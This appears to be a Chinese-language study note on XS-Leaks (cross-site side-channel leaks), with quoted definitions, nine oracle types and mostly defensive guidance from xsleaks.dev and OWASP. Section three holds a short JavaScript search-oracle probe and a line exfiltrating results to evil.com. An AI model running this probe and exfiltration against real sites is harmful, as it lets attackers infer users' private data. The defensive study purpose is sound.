# r1246A · XS-Leaks 跨站泄漏（全文 · 2026-12-11 实拉）

> 来源（≥2 独立域一手）：① xsleaks.dev 官方 wiki 首页 + `docs/defenses/opt-in/`（WebFetch 逐字）；② OWASP XS Leaks 速查表（blog.gitcode.com 转载全文）；③ 微信安全长文「XS-Leaks 跨站泄漏：从侧信道 oracle 到用户数据枚举」（mp.weixin.qq.com / 77169.net 双站）；④ browserinsight.net《跨站登录检测》。均为 2026-12-11 实拉。

## 一、官方定义（xsleaks.dev 逐字）

- `Cross-site leaks (aka XS-Leaks, XSLeaks) are a class of vulnerabilities derived from side-channels built into the web platform.`
- `They take advantage of the web's core principle of composability, which allows websites to interact with each other, and abuse legitimate mechanisms to infer information about the user.`
- `The pieces of information used for an XS-Leak usually have a binary form and are referred to as "oracles". Oracles generally answer with YES or NO to cleverly prepared questions in a way that is visible to an attacker.`
- `instead of allowing other websites to perform actions on behalf of a user, XS-Leaks can be used to infer information about a user.`（与 CSRF 分工）
- 例子：`bank.com/my_receipt?q=groceries` 作为 `<script>` 载入，`onload`（200=买过）/`onerror`（404=没买过）暴露结果，浏览器默认带 Cookie，`evil.com` 读不到响应 body 但能读事件。
- 根因：`Oftentimes applications are vulnerable to some cross-site information leaks without having done anything wrong.` `It is challenging to fix the root cause of XS-Leaks at the browser level because in many cases doing so would break existing websites.`
- 来源三类：Browser APIs（Frame Counting / Timing Attacks）；Browser implementation details and bugs（Connection Pooling / typeMustMatch）；Hardware bugs（Speculative Execution）。
- 历史：timing attacks 至少 2000 年已知；2015 Gelernter & Herzberg《Cross-Site Search Attacks》对 Google/Microsoft 做 XS-Search。

## 二、九类 oracle（微信安全长文 / OWASP 交叉）

1. XS-Search：搜索/邮箱/好友接口逐字符爆破。
2. Error Events：`onerror`/`onload` 监听跨域资源加载（200 vs 404）。
3. Frame Counting：`iframe.contentWindow.length` 按登录态渲染不同 frame 数。
4. Navigation Attacks：redirect 链长度、window.open 拦截、hash 改变。
5. Cache Probing：`performance.getEntries()` 按加载时长判缓存命中。
6. ID Attribute：DOM id 差异作 oracle（现代浏览器多已堵）。
7. PostMessage Broadcasts：SSO 按登录态回不同消息。
8. 滥用 CORB/CORP：不同状态返回不同 MIME，阻断行为差异可观测。
9. Timing Attacks：clock / network / execution / hybrid / connection pool。

## 三、XS-Search 四步（逐字）

```js
// ① 定义 Hit/Miss
function testOracle(query) {
  return new Promise(resolve => {
    const img = new Image();
    img.src = `https://target.com/api/search?q=${query}&cb=${Date.now()}`;
    img.onerror = () => resolve(false); // 404 Miss
    img.onload  = () => resolve(true);  // 200 Hit
  });
}
// ② 逐字符爆破：?q=h→Hit, ?q=ha→Hit, ?q=hb→Miss
// ③ 长字符串回退：h 与 ha 都命中取更长
// ④ 在 evil.com 自己上下文外带：fetch('https://evil.com/collect?d='+result)
```

## 四、防御（xsleaks.dev opt-in 页 + OWASP，逐字）

官方 opt-in 五机制（原文）：
- `Fetch Metadata` — `allows the application to determine how and why a request was initiated so that it can choose to reject any malicious requests`
- `Cross-Origin-Opener-Policy` — `prevent other websites from interacting with it via window.open or window.opener`
- `Cross-Origin-Resource-Policy` — `prevent other sites from including specific resources`
- `Framing Protections` — `define what sites are allowed to frame it`
- `SameSite Cookies` — `determine which requests from third party sites can include cookies`
- 原文注：`mechanisms can overlap in terms of the techniques they defend against` → 需组合。

OWASP 补充：
- 缓存 token：`/avatars/admin.svg?token=be930b8cfb...`，token 每用户上下文唯一、攻击者猜不出即无法探测缓存命中。
- `Cache-Control: no-store`：放弃缓存性能换不可探测。
- 状态码统一：404 也回 200 + 空 body，令 200/404 oracle 失效。
- `Cross-Origin-Resource-Policy: same-origin` / `Cross-Origin-Opener-Policy: same-origin` / `Cross-Origin-Embedder-Policy: require-corp`。
- 接口限速 + WAF 风控（XS-Search 特征是短时间高频相似请求）。
- `X-Frame-Options: DENY` + `CSP frame-ancestors 'none'` 堵 Frame Counting；会话 Cookie 优先 `SameSite=Strict`、至少 `Lax`，禁止无 `Secure` 的 `None`。
- Chrome 已默认缓存与存储分区，但第三方 Cookie 仍默认发送（除非用户开启拦截）——登录检测类 XS-Leak 被大幅削弱但未归零。

## 五、边界与分工

- 不直接 RCE、不直接偷 Cookie；价值在「把跨域接口变 oracle 逐 bit 推断」。
- 无银弹：Cookie / 响应头 / 状态码 / 风控四路并进。
- 与 §r1221A Web 缓存欺骗分工：那是缓存/origin URL 解析差异把私密响应**存成静态**，本条借**已存在的**缓存/状态码/事件差异做读取；与 §r1223A IDOR（改 ID 越权读对象）分工：IDOR 是直接越权读 body，XS-Leak 是读不到 body 只能观测行为差异。
